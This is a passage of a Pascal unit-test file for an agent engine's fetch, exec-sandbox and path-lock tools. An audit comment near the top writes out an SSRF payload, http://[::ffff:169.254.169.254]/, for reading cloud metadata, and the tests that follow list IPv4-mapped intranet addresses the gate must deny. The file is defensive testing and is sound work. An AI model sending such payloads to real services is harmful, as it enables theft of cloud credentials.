    CheckEqual(kFlockEmptyPathReason, Reason, 'acquire empty path single-source');
    { 表满两入口真路：灌满 kPathLockMaxEntries 活条目后，新路径同词拒绝 }
    Full := True;
    for I := 0 to kPathLockMaxEntries - 1 do
      if Tbl.TryAcquire('/r817/e' + IntToStr(I), plmRead, Reason) <> pldHold then
        Full := False;
    CheckTrue(Full, 'fill entries all hold');
    CheckEqual(Ord(pldReject), Ord(Tbl.TryAcquire('/r817/overflow', plmRead, Reason)), 'try overflow rejects');
    CheckEqual(FlockTableFullReason('/r817/overflow'), Reason, 'try overflow single-source');
    CheckEqual(Ord(pldReject), Ord(Tbl.Acquire('/r817/overflow', plmRead, 0, nil, Reason)), 'acquire overflow rejects');
    CheckEqual(FlockTableFullReason('/r817/overflow'), Reason, 'acquire overflow single-source');
    { waiters full 真路须 ≥kPathLockMaxWaiters 阻塞线程并发，门测成本过高：
      纯面全串 + 前缀常量即钉住，消费点由 R817 单源接线两腿覆盖 }
  finally
    Tbl.Free;
  end;
end;

{ R818：fetch 回环字面量单源（显式主机门 + 解析后验门两腿同词；SSRF 双门防漂移） }
{ H13（2026-11-26 全仓审查）：SSRF 字面量门漏 IPv4-mapped IPv6。
  `::ffff:127.0.0.1` 解析为 00..00 FF FF 7F 00 00 01，原实现只判「全 0 环回」
  与 fe80/fc00/ff/2001:db8，全部不命中 ⇒ 判为公网放行。攻击者用
  `http://[::ffff:169.254.169.254]/` 即可读云元数据。本门钉住 mapped 形态。 }
procedure TestNetLiteralIntranetV4MappedV6;
begin
  { 环回：mapped 形态必须与 IPv4 同判。 }
  CheckTrue(NetHostIsLiteralIntranet('::ffff:127.0.0.1'), 'mapped loopback denied');
  CheckTrue(NetHostIsLiteralIntranet('::ffff:127.1.2.3'), 'mapped 127/8 denied');
  { 云元数据链路本地。 }
  CheckTrue(NetHostIsLiteralIntranet('::ffff:169.254.169.254'),
    'mapped link-local metadata denied');
  { RFC1918 私网三种。 }
  CheckTrue(NetHostIsLiteralIntranet('::ffff:10.0.0.1'), 'mapped 10/8 denied');
  CheckTrue(NetHostIsLiteralIntranet('::ffff:172.16.0.1'), 'mapped 172.16/12 denied');
  CheckTrue(NetHostIsLiteralIntranet('::ffff:192.168.1.1'), 'mapped 192.168/16 denied');
  { 未指定 / 组播 / CGNAT。 }
  CheckTrue(NetHostIsLiteralIntranet('::ffff:0.0.0.0'), 'mapped unspecified denied');
  CheckTrue(NetHostIsLiteralIntranet('::ffff:224.0.0.1'), 'mapped multicast denied');
  CheckTrue(NetHostIsLiteralIntranet('::ffff:100.64.0.1'), 'mapped CGNAT denied');
  { 公网 mapped 仍须放行（不得过度拒绝）。 }
  CheckFalse(NetHostIsLiteralIntranet('::ffff:8.8.8.8'), 'mapped public allowed');
  CheckFalse(NetHostIsLiteralIntranet('::ffff:1.1.1.1'), 'mapped public allowed 2');
  { 原生 IPv6 回归：既有判定不得被改坏。 }
  CheckTrue(NetHostIsLiteralIntranet('::1'), 'native loopback still denied');
  CheckTrue(NetHostIsLiteralIntranet('::'), 'native unspecified still denied');
  CheckTrue(NetHostIsLiteralIntranet('fe80::1'), 'native link-local still denied');
  CheckTrue(NetHostIsLiteralIntranet('fc00::1'), 'native ULA still denied');
  CheckFalse(NetHostIsLiteralIntranet('2606:4700:4700::1111'), 'native public allowed');
end;

{ M9（2026-11-26 全仓审查）：fetch 响应体无上限缓冲 —— 上限必须下推到传输层。 }
procedure TestFetchMaxBytesPushedToTransport;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  Hold: IFetchTransport;
begin
  K3FetchCtx(Ctx);
  GFetchFakeObj := TFakeFetchTransport.Create;
  GFetchFake := GFetchFakeObj;
  Hold := GFetchFakeObj;
  try
    SetLength(GFetchFakeObj.Body, 500);
    FillChar(GFetchFakeObj.Body[1], 500, Ord('x'));
    SetFetchTransportFactory(@K3FetchFactory);
    try
      TryJsonParse('{"url":"https://example.com/doc","max_bytes":32}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'fake ok');
      CheckTrue(Res.Ok, 'ok');
      CheckEqual(Int64(32), GFetchFakeObj.LastMaxBytes,
        'M9: max_bytes must be pushed into the transport (old impl passed 0 = unbounded)');
      CheckTrue(Pos('...[truncated: max_bytes reached]', string(Res.Text)) > 0,
        'truncation marker still applied');
    finally
      SetFetchTransportFactory(nil);
    end;
  finally
    GFetchFake := nil;
    GFetchFakeObj := nil;
  end;
end;

procedure TestFetchLoopbackLiteralSingleSource;
begin
  CheckEqual('127.', kFetchLoopbackV4Prefix, 'const single-source');
  CheckEqual('::1', kFetchLoopbackV6, 'const single-source');
  CheckEqual('::ffff:127.0.0.1', kFetchLoopbackV6Mapped, 'const single-source');
  { 显式主机门真路：三字面量各正 + 负 }
  CheckTrue(FetchIsExplicitLocalHost(kFetchLoopbackV4Prefix + '0.0.1'), 'explicit v4 loopback');
  CheckTrue(FetchIsExplicitLocalHost(kFetchLoopbackV6), 'explicit v6 loopback');
  CheckTrue(FetchIsExplicitLocalHost(kFetchLoopbackV6Mapped), 'explicit v6 mapped');
  CheckFalse(FetchIsExplicitLocalHost('128.0.0.1'), 'non-loopback v4 not explicit');
  { 解析后验门真路：三字面量各正 + 负 }
  CheckTrue(FetchResolvedIsLoopback(kFetchLoopbackV4Prefix + '9.9.9'), 'resolved v4 loopback');
  CheckTrue(FetchResolvedIsLoopback(kFetchLoopbackV6), 'resolved v6 loopback');
  CheckTrue(FetchResolvedIsLoopback(kFetchLoopbackV6Mapped), 'resolved v6 mapped');
  CheckFalse(FetchResolvedIsLoopback('10.0.0.1'), 'resolved private not loopback');
end;

{ H3（2026-11-26 全仓审查）：Landlock 子进程 argv **布局**。
  旧实现只分配 5+nw+nr 个槽位，却按 6+nw+nr 写入 ⇒ 末尾越界写（release 无
  {$R+} 静默覆盖相邻堆），且最后一个 RoBind 从未传给子进程 ⇒ 子侧
  `ParamCount < 6+nw+nr` 恒真、exit 125：Landlock 第二道防线等于不存在。
  本门直接钉住布局与父子索引一致性（nw=0/nr=0、nw=2/nr=1、nw=0/nr=3）。 }
procedure TestLandlockSpecArgsLayout;
var
  Spec: TSandboxSpec;
  A: TStringArray;
begin
  Spec := Default(TSandboxSpec);
  Spec.ReadOnlyRoot := True;
  A := BuildLandlockSpecArgs('/root', Spec);
  CheckEqual(6, Length(A), 'H3 nw=0 nr=0: exactly 6 slots');
  CheckEqual('--landlock-confine-child', A[0], 'slot0 flag');
  CheckEqual('', A[1], 'slot1 exe placeholder');
  CheckEqual('/root', A[2], 'slot2 logical root');
  CheckEqual('1', A[3], 'slot3 roro on');
  CheckEqual('0', A[4], 'slot4 nw=0');
  CheckEqual('0', A[5], 'slot5 nr=0');

  Spec := Default(TSandboxSpec);
  Spec.ReadOnlyRoot := False;
  SetLength(Spec.Writable, 2);
  Spec.Writable[0] := '/w0';
  Spec.Writable[1] := '/w1';
  SetLength(Spec.RoBinds, 1);
  Spec.RoBinds[0] := '/r0';
  A := BuildLandlockSpecArgs('/root', Spec);
  CheckEqual(9, Length(A), 'H3 nw=2 nr=1: 9 slots');
  CheckEqual('0', A[3], 'slot3 roro off');
  CheckEqual('2', A[4], 'slot4 nw=2');
  CheckEqual('/w0', A[5], 'slot5 w0');
  CheckEqual('/w1', A[6], 'slot6 w1');
  CheckEqual('1', A[7], 'slot7 nr=1 (child reads ParamStr(6+nw))');
  CheckEqual('/r0', A[8], 'slot8 r0 (child reads ParamStr(7+nw))');

  Spec := Default(TSandboxSpec);
  Spec.ReadOnlyRoot := True;
  SetLength(Spec.RoBinds, 3);
  Spec.RoBinds[0] := '/a';
  Spec.RoBinds[1] := '/b';
  Spec.RoBinds[2] := '/c';
  A := BuildLandlockSpecArgs('/root', Spec);
  CheckEqual(9, Length(A), 'H3 nw=0 nr=3: 9 slots');
  CheckEqual('0', A[4], 'slot4 nw=0');
  CheckEqual('3', A[5], 'slot5 nr=3');
  CheckEqual('/a', A[6], 'slot6 r0');
  CheckEqual('/b', A[7], 'slot7 r1');
  CheckEqual('/c', A[8], 'slot8 r2 - last RoBind must reach the child');
end;

procedure TestExecSandboxUnavailableSingleSource;
begin
  CheckEqual('sandboxed: bwrap unavailable, landlock confine failed', kExecSandboxConfineFailed, 'const single-source');
  CheckEqual('sandboxed: bwrap unavailable, landlock unavailable', kExecSandboxUnavailable, 'const single-source');
end;

procedure TestExecOomExitSingleSource;
begin
  CheckEqual('MB): ', kExecOomMemSuffix, 'const single-source');
  CheckEqual('failed (exit ', kExecFailedExitPrefix, 'const single-source');
  CheckEqual('): ', kExecFailedExitInfix, 'const single-source');
  CheckEqual('out of memory (limit 512MB): oom', ExecOomText(512, 'oom'), 'pure single-source');
  CheckEqual('failed (exit 1): boom', ExecFailedExitText(1, 'boom'), 'pure single-source');
end;

procedure TestExecLimitBaseSingleSource;
begin
  CheckEqual('tools.exec_mem_limit_mb out of range (want 64..8192MB', kExecLimitMemBase, 'const single-source');
  CheckEqual('tools.exec_cpu_limit_s out of range (want 5..3600s', kExecLimitCpuBase, 'const single-source');
  CheckEqual('tools.exec_cpu_quota_pct out of range (want 1..400pct', kExecLimitQuotaBase, 'const single-source');
  CheckEqual('tools.exec_oom_score_adj out of range (want -1000..1000', kExecLimitOomBase, 'const single-source');
  CheckEqual('tools.exec limit out of range: ', kExecLimitUnknownPrefix, 'const single-source');
end;

procedure TestExecOutputLimitedSingleSource;
begin
  CheckEqual('...[exec output limited at ', kExecOutputLimitedPrefix, 'const single-source');
  CheckEqual(' bytes: increase memory limit for larger buffer]', kExecOutputLimitedSuffix, 'const single-source');
  CheckEqual('...[exec output limited at 8 bytes: increase memory limit for larger buffer]', ExecOutputLimitedHint(8), 'pure single-source');
end;

procedure TestK13Fixtures;
var
  D: TBytes;
  V: TImageInspectVerdict;
  Detail: string;
  Dir: string;
begin
  Dir := FixtureImageDir;
  D := ReadFile(PathJoinN([Dir, 'notimage.bin']));
  CheckFalse(ImageInspectBytes(D, V, Detail), 'sniff fails');
  CheckEqual(Ord(iivSniffFail), Ord(V), 'sniff verdict');
  D := ReadFile(PathJoinN([Dir, 'denied.qoi']));
  CheckFalse(ImageInspectBytes(D, V, Detail), 'format denied');
  CheckEqual(Ord(iivFormatDenied), Ord(V), 'denied verdict, got=' + Detail);
  D := ReadFile(PathJoinN([Dir, 'truncated.png']));
  CheckFalse(ImageInspectBytes(D, V, Detail), 'truncated fails');
  CheckEqual(Ord(iivTruncated), Ord(V), 'truncated verdict, got=' + Detail);
  D := ReadFile(PathJoinN([Dir, 'large.bmp']));
  CheckFalse(ImageInspectBytes(D, V, Detail), 'large fails closed');
  CheckTrue((V = iivTruncated) or (V = iivTooLarge), 'large verdict fenced');
end;

{ ── E3 路径锁 ───────────────────────────────────────────────────────────── }

procedure TestFlockModeOf;
begin
  CheckEqual(Ord(plmWrite), Ord(PathLockModeOf('WriteFile', False)), 'write exclusive');
  CheckEqual(Ord(plmWrite), Ord(PathLockModeOf('ApplyPatch', False)), 'patch exclusive');
  CheckEqual(Ord(plmRead), Ord(PathLockModeOf('ReadFile', False)), 'read shared');
  CheckEqual(Ord(plmRead), Ord(PathLockModeOf('Grep', False)), 'grep shared');
  CheckEqual(Ord(plmRead), Ord(PathLockModeOf('Lsp', False)), 'lsp shared');
end;

procedure TestFlockReadShared;
var
  Tbl: TPathLockTable;
  Reason: string;
begin
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'r1 hold');
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'r2 hold shared');
    CheckEqual(Ord(pldQueue), Ord(Tbl.TryAcquire('/a/b.txt', plmWrite, Reason)), 'w queues');
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/other.txt', plmWrite, Reason)), 'other path free');
    Tbl.Release('/a/b.txt', plmRead);
    Tbl.Release('/a/b.txt', plmRead);
  finally
    Tbl.Free;
  end;
end;

procedure TestFlockWriteExclusive;
var
  Tbl: TPathLockTable;
  Reason: string;
begin
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmWrite, Reason)), 'w hold');
    CheckEqual(Ord(pldQueue), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'r queues on writer');
    Tbl.Release('/a/b.txt', plmWrite);
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'r holds after release');
    Tbl.Release('/a/b.txt', plmRead);
  finally
    Tbl.Free;
  end;
end;

procedure TestFlockWritePriority;
var
  Tbl: TPathLockTable;
  Reason: string;
begin
  { 写优先防饿死：写等待期间新读不兼容，只能排队 }
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'r1 hold');
    CheckEqual(Ord(pldQueue), Ord(Tbl.TryAcquire('/a/b.txt', plmWrite, Reason)), 'w queues try');
    Tbl.Release('/a/b.txt', plmRead);
    CheckEqual(Ord(pldHold), Ord(Tbl.Acquire('/a/b.txt', plmWrite, 5000, nil, Reason)), 'w holds after drain');
    CheckEqual(Ord(pldQueue), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'new read queues on writer');
    Tbl.Release('/a/b.txt', plmWrite);
  finally
    Tbl.Free;
  end;
end;

procedure TestFlockCancelTimeout;
var
  Tbl: TPathLockTable;
  Reason: string;
  D: TPathLockDecision;
  Src: ICancellationSource;
begin
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmWrite, Reason)), 'w hold');
    Src := CreateCancellationSource;
    Src.Cancel;
    D := Tbl.Acquire('/a/b.txt', plmRead, -1, Src.Token, Reason);
    CheckEqual(Ord(pldReject), Ord(D), 'cancelled rejects');
    CheckTrue(Pos('cancelled', Reason) > 0, 'cancel named');
    D := Tbl.Acquire('/a/b.txt', plmRead, 60, nil, Reason);
    CheckEqual(Ord(pldReject), Ord(D), 'timeout rejects');
    CheckTrue(Pos('timeout', Reason) > 0, 'timeout named');
    Tbl.Release('/a/b.txt', plmWrite);
  finally
    Tbl.Free;
  end;
end;

{ T5 flock 极端语义：独占等待者截流（写优先防饿死）+ 取消无 phantom 残留。
  语义零改；两条等价门测直接驱动 TPathLockTable 真路径（grok
  file_operation_lock.rs needs_wait/exclusive/cancel-撤销同形）。 }
type
  PFlockWriterCtx = ^TFlockWriterCtx;
  TFlockWriterCtx = record
    Tbl: TPathLockTable;
    GotHold: Boolean;
    Decision: TPathLockDecision;
    CancelSrc: ICancellationSource;
  end;

procedure FlockWriterProc(AData: Pointer);
var
  C: PFlockWriterCtx;
  Reason: string;
  Tok: ICancellationToken;
begin
  C := PFlockWriterCtx(AData);
  Tok := nil;
  if C^.CancelSrc <> nil then
    Tok := C^.CancelSrc.Token;
  C^.Decision := C^.Tbl.Acquire('/a/b.txt', plmWrite, 30000, Tok, Reason);
  C^.GotHold := C^.Decision = pldHold;
end;

procedure TestFlockWriterStarvationBlocked;
var
  Tbl: TPathLockTable;
  Pool: IThreadPool;
  Ctx: TFlockWriterCtx;
  Reason: string;
  E, W: Integer;
  T0: UInt64;
begin
  { 读持有 + 写排队（WriteWaiters=1）时，后到读必须排队不得插队 }
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'reader holds');
    Ctx.Tbl := Tbl;
    Ctx.GotHold := False;
    Ctx.Decision := pldReject;
    Ctx.CancelSrc := nil;
    Pool := ThreadPool(1);
    Pool.SubmitDirect(@Ctx, @FlockWriterProc);
    T0 := GetTickCount64;
    repeat
      Tbl.Snapshot(E, W);
      if W >= 1 then
        Break;
    until GetTickCount64 - T0 > 5000;
    Tbl.Snapshot(E, W);
    CheckTrue(W >= 1, 'writer queued (exclusive waiter ahead)');
    CheckEqual(Ord(pldQueue), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'late reader queues behind writer');
    Tbl.Release('/a/b.txt', plmRead);
    Pool.WaitAll;
    Pool.Shutdown;
    Pool := nil;
    CheckTrue(Ctx.GotHold, 'writer holds after drain');
    Tbl.Release('/a/b.txt', plmWrite);
    Tbl.Snapshot(E, W);
    CheckEqual(Int64(0), Int64(E), 'no entries leaked');
    CheckEqual(Int64(0), Int64(W), 'no waiters left');
  finally
    Tbl.Free;
  end;
end;

procedure TestFlockCancelNoPhantom;
var
  Tbl: TPathLockTable;
  Pool: IThreadPool;
  Ctx: TFlockWriterCtx;
  Src: ICancellationSource;
  Reason: string;
  E, W: Integer;
  T0: UInt64;
begin
  { 排队写被取消后：计数归零无 phantom，后到读可直接持有 }
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'reader holds');
    Src := CreateCancellationSource;
    Ctx.Tbl := Tbl;
    Ctx.GotHold := False;
    Ctx.Decision := pldHold;
    Ctx.CancelSrc := Src;
    Pool := ThreadPool(1);
    Pool.SubmitDirect(@Ctx, @FlockWriterProc);
    T0 := GetTickCount64;
    repeat
      Tbl.Snapshot(E, W);
      if W >= 1 then
        Break;
    until GetTickCount64 - T0 > 5000;
    Tbl.Snapshot(E, W);
    CheckTrue(W >= 1, 'writer queued before cancel');
    Src.Cancel;
    Pool.WaitAll;
    Pool.Shutdown;
    Pool := nil;
    CheckEqual(Ord(pldReject), Ord(Ctx.Decision), 'cancelled writer rejects');
    CheckFalse(Ctx.GotHold, 'cancelled writer holds nothing');
    Tbl.Snapshot(E, W);
    CheckEqual(Int64(0), Int64(W), 'no phantom waiters after cancel');
    Tbl.Release('/a/b.txt', plmRead);
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/a/b.txt', plmRead, Reason)), 'read holds after cancel drain');
    Tbl.Release('/a/b.txt', plmRead);
    Tbl.Snapshot(E, W);
    CheckEqual(Int64(0), Int64(E), 'no entries leaked');
  finally
    Tbl.Free;
  end;
end;

procedure TestFlockNormalize;
var
  Tbl: TPathLockTable;
begin
  Tbl := TPathLockTable.Create;
  try
    CheckEqual('/a/b.txt', Tbl.NormalizePath('/a/b.txt/'), 'trailing slash');
    CheckEqual('/a/b.txt', Tbl.NormalizePath('  /a/b.txt  '), 'trimmed');
    { T3 路径单源：a/../b 与 ./x 归一（core PathNormalize 经门面）。 }
    CheckEqual('/a/b.txt', Tbl.NormalizePath('/a/x/../b.txt'), 'dotdot collapses');
    CheckEqual('/a/b.txt', Tbl.NormalizePath('/a/./b.txt'), 'dot collapses');
  finally
    Tbl.Free;
  end;
end;

{ D2-T9：清槽复用——release 后空槽被建表复用，表长度不增长；
  反复 50 次 acquire/release 同路径后条目数仍为首轮值（稳态零增长），
  且满表语义不变（1024 上限仍由 kPathLockMaxEntries 守卫）。 }
procedure TestFlockSlotReuse;
var
  Tbl: TPathLockTable;
  Reason: string;
  E1, E2, W: Integer;
  I: Integer;
begin
  Tbl := TPathLockTable.Create;
  try
    CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/r/a.txt', plmRead, Reason)), 'first hold');
    Tbl.Release('/r/a.txt', plmRead);
    Tbl.Snapshot(E1, W);
    for I := 1 to 50 do
    begin
      CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/r/a.txt', plmRead, Reason)), 'reuse hold');
      Tbl.Release('/r/a.txt', plmRead);
    end;
    Tbl.Snapshot(E2, W);
    CheckEqual(E1, E2, 'steady-state zero growth');
    CheckEqual(0, W, 'no waiters leak');
    { 双路径交替复用同样不增长 }
    for I := 1 to 20 do
    begin
      CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/r/b.txt', plmWrite, Reason)), 'b hold');
      Tbl.Release('/r/b.txt', plmWrite);
      CheckEqual(Ord(pldHold), Ord(Tbl.TryAcquire('/r/a.txt', plmRead, Reason)), 'a hold again');
      Tbl.Release('/r/a.txt', plmRead);
    end;
    Tbl.Snapshot(E2, W);
    CheckTrue(E2 <= E1 + 1, 'two-path reuse bounded');
  finally
    Tbl.Free;
  end;
end;

{ T3 点段单源：反斜杠点段同判忽略（含 Windows 分隔符）。 }
procedure TestFuzzyDotBackslash;
begin
  CheckTrue(FuzzyIsIgnoredPath('.git/config'), 'slash dot head');
  CheckTrue(FuzzyIsIgnoredPath('a/.b/c'), 'slash dot segment');
  CheckTrue(FuzzyIsIgnoredPath('a\.b\c'), 'backslash dot segment');
  CheckFalse(FuzzyIsIgnoredPath('a/b/c'), 'plain kept');
end;

{ T4 换行单源：detect→normalize→convert back 纯函数矩阵。 }
procedure TestLineEndingLeaf;
begin
  CheckEqual('crlf', DetectLineEnding('a' + #13#10 + 'b' + #13#10), 'crlf detected');
  CheckEqual('lf', DetectLineEnding('a' + #10 + 'b' + #10), 'lf detected');
  CheckEqual('cr', DetectLineEnding('a' + #13 + 'b' + #13), 'cr detected');
  CheckEqual('none', DetectLineEnding('abc'), 'none detected');
  CheckEqual('a' + #10 + 'b', NormalizeToLF('a' + #13#10 + 'b'), 'crlf normalized');
  CheckEqual('a' + #10 + 'b', NormalizeToLF('a' + #13 + 'b'), 'cr normalized');
  CheckEqual('a' + #13#10 + 'b', ConvertBackToEOL('a' + #10 + 'b', 'crlf'), 'crlf written back');
  CheckEqual('a' + #10 + 'b', ConvertBackToEOL('a' + #10 + 'b', 'lf'), 'lf passthrough');
  CheckEqual('a' + #10 + 'b', ConvertBackToEOL('a' + #10 + 'b', 'none'), 'none passthrough');
  CheckEqual('a' + #13 + 'b', ConvertBackToEOL('a' + #10 + 'b', 'cr'), 'cr written back');
  CheckEqual('a' + #10 + 'b', ConvertBackToEOL('a' + #10 + 'b', ''), 'empty eol passthrough');
  CheckEqual('a' + #10 + 'b', ConvertBackToEOL('a' + #10 + 'b', 'BOGUS'), 'bogus eol passthrough');
  CheckEqual('none', DetectLineEnding(''), 'empty detects none');
  CheckEqual('', NormalizeToLF(''), 'empty normalizes empty');
  CheckEqual('', ConvertBackToEOL('', 'crlf'), 'empty converts empty');
  CheckEqual('lf', DetectLineEnding('a' + #10 + 'x' + #13#10), 'mixed uses first hit');
end;

{ T4：补丁换行保留——CRLF 原文 Split+Join 往返保持 CRLF。 }
procedure TestPatchEolPreserve;
var
  Lines: TStringArray;
  EndsNL: Boolean;
  EOL: string;
begin
  SplitPatchText('a' + #13#10 + 'b' + #13#10, Lines, EndsNL, EOL);
  CheckEqual('crlf', EOL, 'split remembers crlf');
  CheckTrue(EndsNL, 'ends nl kept');
  CheckEqual(2, Length(Lines), 'two lines');
  CheckEqual('a' + #13#10 + 'b' + #13#10, JoinPatchLines(Lines, EndsNL, EOL), 'crlf roundtrip');
  SplitPatchText('a' + #10 + 'b' + #10, Lines, EndsNL, EOL);
  CheckEqual('lf', EOL, 'split remembers lf');
  CheckEqual('a' + #10 + 'b' + #10, JoinPatchLines(Lines, EndsNL, EOL), 'lf roundtrip');
  SplitPatchText('a' + #10 + 'b', Lines, EndsNL, EOL);
  CheckFalse(EndsNL, 'no trailing nl');
  CheckEqual('a' + #10 + 'b', JoinPatchLines(Lines, EndsNL, EOL), 'no-trailing roundtrip');
  SplitPatchText('', Lines, EndsNL, EOL);
  CheckEqual('none', EOL, 'empty split eol none');
  CheckFalse(EndsNL, 'empty split no ends');
end;

{ L6 codeServer888 §5b：执行上限裁决面（纯判定 + pre-spawn 拒；旧名
  TestExecMemCapKillsChild 借杀伤之名验收裁决，B3 诚实化改名；真杀伤见
  TestExecMemCapKillsChildReal）。内核强制经 core.process 落实，
  本过程只钉 code888 侧裁决行为。 }
procedure TestExecMemCpuResolveDeny;
var
  Ok: Boolean;
  ECtx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  MemMb, CpuS: Int64;
  MemOk, CpuOk: Boolean;
begin
  CheckEqual(Int64(512), ExecMemMbResolve(0, Ok), 'unset to default keeps engine serving');
  CheckTrue(Ok, 'unset ok');
  ExecMemMbResolve(1, Ok);
  CheckFalse(Ok, '1MB under floor rejected pre-spawn');
  ExecMemMbResolve(1 shl 20, Ok);
  CheckFalse(Ok, '1TB over ceiling rejected pre-spawn');
  CheckEqual(Int64(60), ExecCpuSResolve(0, Ok), 'cpu zero default keeps engine serving');
  CheckTrue(Ok, 'cpu zero ok');
  ExecCpuSResolve(99999, Ok);
  CheckFalse(Ok, 'cpu over ceiling rejected pre-spawn');
  { 字节面：0→512M 缺省字节；界外返 0 由调用方拒。 }
  CheckEqual(Int64(512) * 1024 * 1024, ExecMemLimitBytes(0), 'bytes default');
  CheckEqual(Int64(0), ExecMemLimitBytes(1), 'bytes oor zero');
  { 窄片裁决面：0/0→512/60 全 ok；界外单维 False。 }
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := '/tmp';
  CheckTrue(ResolveExecMemCpuLimits(ECtx, MemMb, CpuS, MemOk, CpuOk), 'zero slice ok');
  CheckEqual(Int64(512), MemMb, 'slice mem default');
  CheckEqual(Int64(60), CpuS, 'slice cpu default');
  ECtx.ExecMemLimitMb := 1;
  CheckFalse(ResolveExecMemCpuLimits(ECtx, MemMb, CpuS, MemOk, CpuOk), 'slice mem oor');
  CheckFalse(MemOk, 'slice mem flag');
  { 真实 ToolExec 驱动：界内 echo 直通（子进程建成、引擎继续服务）。 }
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := '/tmp';
  ECtx.ExecMemLimitMb := 512;
  ECtx.ExecCpuLimitS := 60;
  TryJsonParse('{"command":"echo memcap-child-alive"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckTrue(ToolExec(ECtx, Doc.Root, Res), 'in-range echo runs');
  CheckTrue(Res.Ok, 'echo result ok');
  CheckTrue(Pos('memcap-child-alive', string(Res.Text)) > 0, 'child output intact');
  { 真实 ToolExec 驱动：内存界外 pre-spawn 拒（子进程永不建，具名拒收）。 }
  ECtx.ExecMemLimitMb := 1;
  ECtx.ExecCpuLimitS := 60;
  TryJsonParse('{"command":"echo memcap-never-spawned"}', Doc);
  CheckTrue(Assigned(Doc), 'parse oor ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'oor mem refused pre-spawn');
  CheckFalse(Res.Ok, 'oor result not ok');
  CheckTrue(Pos('tools.exec_mem_limit_mb', string(Res.Error)) > 0, 'oor names the key');
  CheckTrue(Pos('memcap-never-spawned', string(Res.Text)) = 0, 'child never built');
  { 真实 ToolExec 驱动：CPU 界外与超时门合并为 pre-spawn 拒（具名拒收）。 }
  ECtx.ExecMemLimitMb := 512;
  ECtx.ExecCpuLimitS := 99999;
  TryJsonParse('{"command":"echo cpucap-never-spawned"}', Doc);
  CheckTrue(Assigned(Doc), 'parse cpu oor ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'oor cpu refused pre-spawn');
  CheckTrue(Pos('tools.exec_cpu_limit_s', string(Res.Error)) > 0, 'cpu oor names the key');
end;

{ L6 T4（M5/M3）：输出联动 + CPU 冻结纯面——ExecMaxOutputFor 取
  min(64MiB, memCap)（0=不限守 64MiB 默认）；ExecTimeoutCpuMin 仅当
  配置超时>0 且 CPU 界内且 cpu*1000 更严才收紧（与旧内联逐项一致）。 }
procedure TestExecMaxOutputCpuMin;
begin
  { T3 OOM 具名谓词：前缀单源包含判定（包装只加前后缀不删原文）。 }
  CheckTrue(IsOomToolError('out of memory (limit 64MB): killed'), 'oom bare hit');
  CheckTrue(IsOomToolError('[Exec] out of memory (limit 512MB): x'),
    'oom wrapped hit');
  CheckFalse(IsOomToolError('timed out after 1000ms'), 'timeout not oom');
  CheckFalse(IsOomToolError(''), 'empty not oom');
  { M5：小帽收紧输出缓冲（64M 帽 → 64MiB 输出帽，防先缓冲再下游裁）。 }
  CheckEqual(Int64(64) * 1024 * 1024, ExecMaxOutputFor(Int64(64) * 1024 * 1024),
    'small cap tightens output');
  { M5：大帽守 64MiB 默认（1G 帽不放大缓冲）。 }
  CheckEqual(Int64(64) * 1024 * 1024, ExecMaxOutputFor(Int64(1024) * 1024 * 1024),
    'big cap keeps default');
  { M5：0=不限守默认。 }
  CheckEqual(Int64(64) * 1024 * 1024, ExecMaxOutputFor(0), 'uncapped keeps default');
  { M3：cpu 更严才收紧（120s 配置 + 60s CPU → 60s）。 }
  CheckEqual(Int64(60000), ExecTimeoutCpuMin(120000, 120000, 60), 'cpu min tightens');
  { M3：cpu 更松守归一（120s 配置 + 3600s CPU → 120s 不变）。 }
  CheckEqual(Int64(120000), ExecTimeoutCpuMin(120000, 120000, 3600), 'cpu loose keeps');
  { M3：配置超时 0（走默认）不二次收紧（归一值直通）。 }
  CheckEqual(Int64(120000), ExecTimeoutCpuMin(120000, 0, 5), 'zero config keeps');
end;

{ E-series T-E4：拒因与 CPU 帽单源——文面改单源三处同变；
  CPU 合并三条件缺一守旧（与旧内联逐项一致）。 }
procedure TestExecDenyAndCpuCapSingleSource;
var
  Cap: Int64;
begin
  { 拒因单源：ToolExec 形（无缺省注）与 daemon 形（含缺省注）各保字面。 }
  CheckTrue(Pos('want 64..8192MB', ExecLimitDeniedReason('mem', 1)) > 0, 'mem range pinned');
  CheckTrue(Pos('512MB', ExecLimitDeniedReason('mem', 1, True)) > 0, 'mem default noted');
  CheckTrue(Pos('want 5..3600s', ExecLimitDeniedReason('cpu', 99999)) > 0, 'cpu range pinned');
  CheckTrue(Pos('60s', ExecLimitDeniedReason('cpu', 99999, True)) > 0, 'cpu default noted');
  { E-series T-E9：配额拒因入单源（daemon 门与 ToolExec 同字面）。 }
